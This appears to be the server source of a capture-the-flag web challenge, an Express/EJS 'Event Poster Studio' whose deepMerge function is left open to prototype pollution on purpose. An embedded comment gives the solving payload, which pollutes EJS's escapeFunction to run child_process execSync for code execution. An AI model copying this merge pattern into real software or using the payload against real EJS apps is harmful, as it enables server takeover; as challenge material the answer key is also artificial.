const express = require('express');
const path = require('path');

const app = express();
app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'views'));
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

const FLAG = process.env.FLAG || 'CTF{dev_flag}';

function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') {
        target[key] = {};
      }
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

app.get('/', (req, res) => {
  res.render('index');
});

app.post('/render', (req, res) => {
  const { title, date, location, notes, themeJson } = req.body;

  const defaultTheme = {
    cardClass: 'card',
    accent: '#7aa2ff',
    titleSize: '32px'
  };

  let parsedTheme = {};
  if (themeJson && themeJson.trim()) {
    try {
      parsedTheme = JSON.parse(themeJson);
    } catch (e) {
      return res.send('<html><body style="background:#1a1a2e;color:#fff;font-family:sans-serif;"><div style="max-width:700px;margin:80px auto;">Invalid JSON</div></body></html>');
    }
  }

  // EXPLOIT_NOTES: Submit themeJson with {"__proto__":{"client":true,"escapeFunction":"process.mainModule.require(\"child_process\").execSync(\"echo $FLAG\").toString()"}} then trigger rendering.
  // VULNERABLE: prototype_pollution
  const mergedTheme = deepMerge(defaultTheme, parsedTheme);

  const model = {
    title: title || 'Untitled Event',
    date: date || 'TBD',
    location: location || 'TBD',
    notes: notes || 'No notes provided.',
    theme: mergedTheme,
    flag: FLAG
  };

  res.render('result', model);
});

app.listen(3000, '0.0.0.0', () => {
  console.log('Event Poster Studio running on 3000');
});